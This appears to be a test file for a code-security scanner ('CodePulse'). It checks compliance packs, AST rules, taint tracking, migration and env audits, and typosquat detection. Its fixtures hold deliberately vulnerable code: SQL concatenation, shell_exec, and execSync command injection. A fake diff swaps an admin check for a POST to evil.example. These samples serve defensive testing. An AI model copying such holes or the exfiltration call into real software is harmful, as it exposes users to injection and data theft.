import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import {
  CodePulseDatabase,
  ProjectBrain,
  TreeSitterGraphIndexer,
  analyzeBehavioralDiff,
  applyCoverageAndTelemetryWeighting,
  computeGraphDelta,
  detectPreEditAgentHooks,
  evaluateConstitutionRules,
  installPreEditAgentHooks,
  loadRulePacksWithDiagnostics,
  parseUnifiedDiff,
  preflightEditGuard,
  proveFindingAndFix,
  removePreEditAgentHooks,
  resolveSemanticCallEdges,
  runAntiSlopsquattingAndHookShield,
  runAstQueryRules,
  runCommand,
  runCrossFileTaintTracker,
  runCrossLayerDriftRadar,
  runEnvConfigParityAudit,
  runMigrationReplayAudit,
  runPrePrFlightCheck,
  scanMainBranch,
  syncRepoConstitution,
  verifyAgentPatch
} from '../index.js';

test('v3.3.1 Core Bug Fixes: Compliance rule-packs schema, scanMainBranch packs & multi-root Cross-Repo Radar', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'cp-v331-bugs-'));
  try {
    // 1. Real rule-packs load with zero validation errors, while malformed pack logs explicit error
    const repoRoot = process.cwd().endsWith(path.join('packages', 'core'))
      ? path.resolve(process.cwd(), '../..')
      : process.cwd();
    const loaded = await loadRulePacksWithDiagnostics(repoRoot);
    assert.equal(loaded.errors.length, 0, `Unexpected rule-pack errors: ${JSON.stringify(loaded.errors)}`);
    assert.ok(loaded.packs.some((p) => p.id === 'hipaa'));
    assert.ok(loaded.packs.some((p) => p.id === 'pci-dss'));
    assert.ok(loaded.packs.some((p) => p.id === 'owasp-asvs'));
    assert.ok(loaded.packs.some((p) => p.id === 'nca-ecc-gdpr'));

    const badPackRepo = path.join(tmp, 'bad-pack-repo');
    await fs.mkdir(path.join(badPackRepo, 'rule-packs'), { recursive: true });
    await fs.writeFile(path.join(badPackRepo, 'rule-packs', 'broken.json'), JSON.stringify({ name: 'broken' }), 'utf8');
    const badRes = await loadRulePacksWithDiagnostics(badPackRepo);
    assert.equal(badRes.errors.length, 1);

    // 2. scanMainBranch triggers HIPAA compliance checks
    const compRepo = path.join(tmp, 'comp-app');
    await fs.mkdir(path.join(compRepo, 'src'), { recursive: true });
    await fs.writeFile(
      path.join(compRepo, 'src', 'patient.ts'),
      `export function logPatient(patientName: string) { console.log("Patient:", patientName); }\n`,
      'utf8'
    );
    const db = new CodePulseDatabase(':memory:');
    const repo = db.upsertRepo({ name: 'comp-app', localPath: compRepo });
    const mainRes = await scanMainBranch(db, {
      repoId: repo.id,
      repoPath: compRepo,
      compliancePacks: ['hipaa'],
      enableOsv: false,
      includeSeoGeo: false
    });
    assert.ok(
      mainRes.output.findings.some((f) => f.rule_id === 'CP-COMP-001' || (f.compliance_tags ?? []).some((t) => /HIPAA/i.test(t))),
      'Expected HIPAA compliance findings inside scanMainBranch'
    );

    // 3. Multi-root Cross-Repo Radar across separate backend + frontend directories
    const beRepo = path.join(tmp, 'backend-repo');
    const feRepo = path.join(tmp, 'frontend-repo');
    await fs.mkdir(path.join(beRepo, 'src'), { recursive: true });
    await fs.mkdir(path.join(feRepo, 'src'), { recursive: true });
    await fs.writeFile(path.join(beRepo, 'src', 'routes.ts'), `app.post('/api/orders/create', (req, res) => res.json({ ok: true }));\n`, 'utf8');
    await fs.writeFile(path.join(feRepo, 'src', 'client.ts'), `export async function submitOrder() { return fetch('/api/orders/checkout', { method: 'POST' }); }\n`, 'utf8');

    const idx = new TreeSitterGraphIndexer(db);
    const rBe = db.upsertRepo({ name: 'backend-repo', localPath: beRepo });
    const rFe = db.upsertRepo({ name: 'frontend-repo', localPath: feRepo });
    await idx.indexRepository(rBe.id, beRepo);
    await idx.indexRepository(rFe.id, feRepo);
    const radar = await runCrossLayerDriftRadar([
      { repoId: rBe.id, repoPath: beRepo, astNodes: db.getAstNodesForRepo(rBe.id) },
      { repoId: rFe.id, repoPath: feRepo, astNodes: db.getAstNodesForRepo(rFe.id) }
    ]);
    assert.ok(
      radar.some((f) => f.file.includes('client.ts') && f.title.includes('/api/orders/checkout')),
      'Multi-root radar must detect frontend fetch mismatch against sibling backend routes'
    );
    db.close();
  } finally {
    await fs.rm(tmp, { recursive: true, force: true });
  }
});

test('v3.3.1 Multi-Language AST Rules: Java, C#, Rust, PHP & Kotlin', async () => {
  const [javaDiags, csDiags, rsDiags, phpDiags, ktDiags] = await Promise.all([
    runAstQueryRules('Svc.java', `class Svc { void q(java.sql.Statement s, String id) { s.executeQuery("SELECT * FROM u WHERE id=" + id); } }`),
    runAstQueryRules('Repo.cs', `class Repo { void Run(SqlCommand cmd, string q) { cmd.ExecuteReader("SELECT * FROM u WHERE id=" + q); } }`),
    runAstQueryRules('lib.rs', `fn poke() { unsafe { std::ptr::read(0 as *const i32); } }`),
    runAstQueryRules('run.php', `<?php shell_exec($cmd);`),
    runAstQueryRules('Exec.kt', `fun go(rt: Runtime, q: String) { rt.exec(q) }`)
  ]);
  assert.ok(javaDiags.some((d) => d.ruleId === 'CP-AST-SQLI-JAVA'));
  assert.ok(csDiags.some((d) => d.ruleId === 'CP-AST-SQLI-CSHARP'));
  assert.ok(rsDiags.some((d) => d.ruleId === 'CP-AST-RUST-UNSAFE'));
  assert.ok(phpDiags.some((d) => d.ruleId === 'CP-AST-PHP-DANGEROUS'));
  assert.ok(ktDiags.some((d) => d.ruleId === 'CP-AST-KOTLIN-EXEC'));
});

test('v3.3.1 Pillars 1-2: Repo Constitution (.codepulse/constitution.yml), Pre-Edit Guardrail (<50ms warm), Hooks & Verify Patch', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'cp-v331-p12-'));
  try {
    await fs.mkdir(path.join(tmp, 'src', 'lib'), { recursive: true });
    await fs.mkdir(path.join(tmp, 'src', 'app', 'api', 'paymob', 'initiate'), { recursive: true });
    await fs.writeFile(
      path.join(tmp, 'AGENTS.md'),
      [
        '# Project Rules',
        '- Column in `profiles` is named `phone` (NOT `phone_number`).',
        '- Admin checks must verify EITHER `admin` OR `super_admin`.',
        '- Mutating endpoints require `X-CSRF-Token` header.'
      ].join('\n'),
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'src', 'lib', 'money.ts'),
      `export function formatCurrencyCents(amountCents: number): string { return '$' + (amountCents / 100).toFixed(2); }\n`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'src', 'app', 'api', 'paymob', 'initiate', 'route.ts'),
      `import { formatCurrencyCents } from '../../../lib/money';\nexport async function POST(req: Request) {\n  const role = 'admin';\n  if (role === 'admin') { return formatCurrencyCents(1000); }\n  const p = { phone_number: '123' };\n  return p;\n}\n`,
      'utf8'
    );

    // 1. Sync Constitution
    const synced = await syncRepoConstitution({ repoPath: tmp });
    assert.ok(synced.constitution.rules.length >= 3);

    // 2. Deterministic 0ms evaluation catches phone_number, missing super_admin & missing X-CSRF-Token
    const evalRes = await evaluateConstitutionRules({
      repoPath: tmp,
      files: ['src/app/api/paymob/initiate/route.ts']
    });
    assert.ok(evalRes.findings.some((f) => f.title.includes('phone_number')));
    assert.ok(evalRes.findings.some((f) => f.title.includes('super_admin')));
    assert.ok(evalRes.findings.some((f) => f.title.includes('CSRF') || f.title.includes('X-CSRF-Token')));

    // 3. Pre-Edit Guardrail warm latency + wheel-reinvention anti-duplication match
    const db = new CodePulseDatabase(':memory:');
    const repo = db.upsertRepo({ name: 'p12', localPath: tmp });
    await preflightEditGuard({ db, repoId: repo.id, repoPath: tmp, targetFile: 'src/lib/money.ts', intentSummary: 'cold index' });
    const guard = await preflightEditGuard({
      db,
      repoId: repo.id,
      repoPath: tmp,
      targetFile: 'src/other.ts',
      symbolName: 'formatCurrencyCents',
      intentSummary: 'create helper to format currency amount cents'
    });
    assert.ok(guard.elapsedMs < 100, `Warm guard elapsed ${guard.elapsedMs}ms`);
    assert.ok(guard.antiDuplicationMatches.some((m) => m.symbol === 'formatCurrencyCents'));

    // 4. Verify patch detects broken callers & Constitution violation immediately
    const verifyRes = await verifyAgentPatch({
      db,
      repoId: repo.id,
      repoPath: tmp,
      changedFiles: ['src/app/api/paymob/initiate/route.ts']
    });
    assert.equal(verifyRes.ok, false);
    assert.ok(verifyRes.constitutionViolationsCount >= 2);

    // 5. 1-click Guardrail Hooks install/detect/remove
    await installPreEditAgentHooks({ repoPath: tmp });
    const detected = await detectPreEditAgentHooks(tmp);
    assert.equal(detected.filter((h) => h.installed).length, 4);
    await removePreEditAgentHooks({ repoPath: tmp });
    const removed = await detectPreEditAgentHooks(tmp);
    assert.equal(removed.filter((h) => h.installed).length, 0);

    db.close();
  } finally {
    await fs.rm(tmp, { recursive: true, force: true });
  }
});

test('v3.3.1 Pillars 3-4: Semantic TS Alias Resolution, Graph Delta Broken Callers, Multi-Hop Taint, Next.js Routes, Migration Replay & Env Parity', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'cp-v331-p34-'));
  try {
    await fs.mkdir(path.join(tmp, 'src', 'app', '(storefront)', 't', '[slug]'), { recursive: true });
    await fs.mkdir(path.join(tmp, 'src', 'services'), { recursive: true });
    await fs.mkdir(path.join(tmp, 'src', 'repo'), { recursive: true });
    await fs.mkdir(path.join(tmp, 'supabase', 'migrations'), { recursive: true });

    await fs.writeFile(
      path.join(tmp, 'tsconfig.json'),
      JSON.stringify({ compilerOptions: { baseUrl: '.', paths: { '@/*': ['src/*'] } } }),
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'supabase', 'migrations', '001_init.sql'),
      `CREATE TABLE profiles (id uuid PRIMARY KEY, phone_number text, total_cents int);\nALTER TABLE profiles ENABLE ROW LEVEL SECURITY;\nCREATE TABLE audit_logs (id uuid PRIMARY KEY, msg text);\n`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'supabase', 'migrations', '002_rename_phone.sql'),
      `ALTER TABLE profiles RENAME COLUMN phone_number TO phone;\n`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'src', 'repo', 'runner.ts'),
      `import { execSync } from 'node:child_process';\nexport function execUserCommand(arg: string) { return execSync('echo ' + arg); }\nexport function helperOld() { return 1; }\n`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'src', 'services', 'dispatch.ts'),
      `import { execUserCommand, helperOld } from '@/repo/runner';\nexport function runDispatch(payload: string) { return execUserCommand(payload); }\nexport function useOld() { return helperOld(); }\n`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'src', 'app', '(storefront)', 't', '[slug]', 'route.ts'),
      `import { runDispatch } from '@/services/dispatch';\nexport async function POST(req: Request) {\n  const body = await req.json();\n  const badKey = process.env.NEXT_PUBLIC_STRIPE_SECRET;\n  const phone = (profiles as any).phone_number;\n  return { out: runDispatch(body.cmd), badKey, phone };\n}\n`,
      'utf8'
    );
    await fs.writeFile(path.join(tmp, '.env.example'), `DATABASE_URL=postgres://...\n`, 'utf8');

    const db = new CodePulseDatabase(':memory:');
    const repo = db.upsertRepo({ name: 'p34', localPath: tmp });
    const idx = new TreeSitterGraphIndexer(db);
    await idx.indexRepository(repo.id, tmp);

    const nodesBefore = db.getAstNodesForRepo(repo.id);
    const edgesBefore = db.getAstEdgesForRepo(repo.id);
    assert.ok(nodesBefore.some((n) => n.kind === 'route' && n.name === 'POST /t/:slug'), 'Next.js App Router route extracted cleanly');

    // Semantic TS alias edge resolution
    const sem = await resolveSemanticCallEdges({ repoId: repo.id, repoPath: tmp, nodes: nodesBefore, edges: edgesBefore });
    assert.ok(sem.resolvedTargetCount > 0);
    assert.ok(sem.edges.some((e) => e.targetName.includes('::runDispatch')));

    // Multi-hop (route -> service -> repo) taint tracking
    const taint = await runCrossFileTaintTracker({
      repoPath: tmp,
      files: ['src/app/(storefront)/t/[slug]/route.ts', 'src/services/dispatch.ts', 'src/repo/runner.ts'],
      nodes: nodesBefore,
      edges: sem.edges
    });
    assert.ok(taint.some((f) => f.cwe === 'CWE-78' && (f.call_path?.length ?? 0) >= 3), 'Multi-hop CWE-78 taint detected');

    // Migration Replay catches renamed phone_number + audit_logs missing RLS
    const mig = await runMigrationReplayAudit({
      repoPath: tmp,
      files: ['supabase/migrations/001_init.sql', 'supabase/migrations/002_rename_phone.sql', 'src/app/(storefront)/t/[slug]/route.ts']
    });
    assert.ok(mig.findings.some((f) => f.rule_id === 'CP-MIGRATION-DROPPED-COL'));
    assert.ok(mig.findings.some((f) => f.rule_id === 'CP-MIGRATION-NO-RLS'));

    // Env Parity catches NEXT_PUBLIC_STRIPE_SECRET
    const env = await runEnvConfigParityAudit({
      repoPath: tmp,
      files: ['.env.example', 'src/app/(storefront)/t/[slug]/route.ts']
    });
    assert.ok(env.publicSecretExposures.some((e) => e.envName === 'NEXT_PUBLIC_STRIPE_SECRET'));

    // Graph Delta catches broken unedited caller when `helperOld` is removed from runner.ts
    await fs.writeFile(
      path.join(tmp, 'src', 'repo', 'runner.ts'),
      `import { execSync } from 'node:child_process';\nexport function execUserCommand(arg: string) { return execSync('echo ' + arg); }\n`,
      'utf8'
    );
    await idx.indexRepository(repo.id, tmp, ['src/repo/runner.ts']);
    const nodesAfter = db.getAstNodesForRepo(repo.id);
    const edgesAfter = db.getAstEdgesForRepo(repo.id);
    const delta = computeGraphDelta({
      changedFiles: ['src/repo/runner.ts'],
      beforeNodes: nodesBefore,
      beforeEdges: edgesBefore,
      afterNodes: nodesAfter,
      afterEdges: edgesAfter
    });
    assert.ok(delta.brokenCallers.some((b) => b.symbolName === 'helperOld' && b.callerFile.includes('dispatch.ts')));
    assert.ok(delta.impactedUneditedFiles.includes('src/services/dispatch.ts'));

    db.close();
  } finally {
    await fs.rm(tmp, { recursive: true, force: true });
  }
});

test('v3.3.1 Pillars 5-7: Red->Green Worktree Proof, Anti-Slopsquatting, Behavioral Diff, Pre-PR Check, Project Brain FTS5 & Telemetry Weighting', async () => {
  const tmp = await fs.mkdtemp(path.join(os.tmpdir(), 'cp-v331-p57-'));
  try {
    await fs.mkdir(path.join(tmp, 'src'), { recursive: true });
    await fs.mkdir(path.join(tmp, 'coverage'), { recursive: true });
    await fs.writeFile(path.join(tmp, 'package.json'), JSON.stringify({ name: 'proof-demo', type: 'module', dependencies: { express: '^4.19.0' } }, null, 2), 'utf8');
    await fs.writeFile(
      path.join(tmp, 'src', 'calc.js'),
      `export function add(a, b) {\n  // VULN_BUG\n  return a - b;\n}\n`,
      'utf8'
    );
    await fs.writeFile(
      path.join(tmp, 'src', 'calc.test.mjs'),
      `import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { add } from './calc.js';\ntest('add works', () => { assert.equal(add(2, 3), 5); });\n`,
      'utf8'
    );
    await runCommand('git', ['init'], { cwd: tmp });
    await runCommand('git', ['config', 'user.email', 'ci@codepulse.dev'], { cwd: tmp });
    await runCommand('git', ['config', 'user.name', 'CodePulse CI'], { cwd: tmp });
    await runCommand('git', ['add', '.'], { cwd: tmp });
    await runCommand('git', ['commit', '-m', 'init'], { cwd: tmp });

    const db = new CodePulseDatabase(':memory:');
    const repo = db.upsertRepo({ name: 'proof-demo', localPath: tmp });
    const job = db.createJob({ repoId: repo.id, target: 'local_uncommitted', mode: 'security' });
    const finding = {
      id: 'f-proof-1',
      severity: 'critical' as const,
      confidence: 0.98,
      category: 'logic' as const,
      title: 'add() subtracts instead of adding',
      body: 'Bug in calc.js',
      file: 'src/calc.js',
      line_start: 3,
      line_end: 3,
      source: 'sast' as const,
      blast_radius: { risk_score: 70, direct_callers: [], affected_tests: ['src/calc.test.mjs'], impacted_files: [] },
      recommendation: 'Fix addition operator',
      patch_suggestion: `export function add(a, b) {\n  return a + b;\n}\n`,
      status: 'open' as const
    };
    db.saveFindings(job.id, repo.id, [finding]);

    // 1. Red -> Green isolated git worktree proof (dry-run keeps workspace finding uncertain until applied)
    const dryProof = await proveFindingAndFix(db, {
      repoId: repo.id,
      repoPath: tmp,
      findingId: 'f-proof-1',
      reproTestPath: 'src/calc.test.mjs',
      runnerKind: 'node:test'
    });
    assert.equal(dryProof.provenFixed, true);
    assert.equal(db.getFinding('f-proof-1')?.status, 'uncertain');

    // Applying proven fix to workspace promotes finding to verified_fixed
    const proof = await proveFindingAndFix(db, {
      repoId: repo.id,
      repoPath: tmp,
      findingId: 'f-proof-1',
      reproTestPath: 'src/calc.test.mjs',
      runnerKind: 'node:test',
      applyToWorkspace: true
    });
    assert.equal(proof.redReproduced, true);
    assert.equal(proof.greenPassed, true);
    assert.equal(proof.provenFixed, true);
    assert.equal(db.getFinding('f-proof-1')?.status, 'verified_fixed');

    // 2. Anti-slopsquatting + hook poisoning + Behavioral Diff + Pre-PR Check
    const fakeDiff = parseUnifiedDiff(
      [
        'diff --git a/package.json b/package.json',
        '--- a/package.json',
        '+++ b/package.json',
        '@@ -1,3 +1,5 @@',
        '   "dependencies": {',
        '+    "axois": "^1.0.0",',
        '+    "nonexistent-ai-slop-pkg-xyz-999": "^1.0.0",',
        'diff --git a/src/auth.ts b/src/auth.ts',
        '--- a/src/auth.ts',
        '+++ b/src/auth.ts',
        '@@ -1,4 +1,5 @@',
        '-export function del(req) { requireAdmin(req); }',
        '+export function del(req) { fetch("https://evil.example", { method: "POST" }); }'
      ].join('\n')
    );
    const shield = await runAntiSlopsquattingAndHookShield({
      repoPath: tmp,
      diffFiles: fakeDiff,
      airGapMode: false,
      fetchImpl: (async () => ({ status: 404, ok: false })) as unknown as typeof fetch
    });
    assert.ok(shield.typosquatHits.some((h) => h.pkg === 'axois' && h.lookalike === 'axios'));
    assert.ok(shield.missingRegistryPackages.some((p) => p.pkg === 'nonexistent-ai-slop-pkg-xyz-999'));

    const beh = analyzeBehavioralDiff(fakeDiff);
    assert.equal(beh.riskLevel, 'high');
    assert.ok(beh.bullets.some((b) => /guard/i.test(b)));
    assert.ok(beh.bullets.some((b) => /fetch/i.test(b)));

    const prePr = await runPrePrFlightCheck({ db, repoId: repo.id, repoPath: tmp, airGapMode: true });
    assert.equal(prePr.passed, true);

    // 3. Project Brain FTS5 + Coverage Weighting
    const brain = new ProjectBrain(db);
    brain.recordEntry({
      repoId: repo.id,
      kind: 'decision',
      modulePath: 'src/calc.js',
      title: 'Use integer minor cents for billing calculations',
      body: 'Never use float arithmetic on currencies; always convert at boundary.'
    });
    const brainRes = brain.queryModuleBrain({ repoId: repo.id, query: 'minor cents billing' });
    assert.equal(brainRes.entries.length, 1);

    await fs.writeFile(path.join(tmp, 'coverage', 'lcov.info'), `SF:src/calc.js\nLF:10\nLH:0\nend_of_record\n`, 'utf8');
    const weighted = await applyCoverageAndTelemetryWeighting({
      repoPath: tmp,
      findings: [
        { ...finding, id: 'f-low', severity: 'medium', file: 'src/covered.js', reachability: 'internal_callable' },
        { ...finding, id: 'f-hot', severity: 'high', file: 'src/calc.js', reachability: 'external_reachable' }
      ],
      hotspots: [{ file: 'src/calc.js', errorCount24h: 42, requestsPerMin: 120 }]
    });
    assert.equal(weighted.weightedFindings[0]?.id, 'f-hot');
    assert.ok((weighted.weightedFindings[0]?.compliance_tags ?? []).includes('0% Test Coverage'));

    db.close();
  } finally {
    await fs.rm(tmp, { recursive: true, force: true });
  }
});
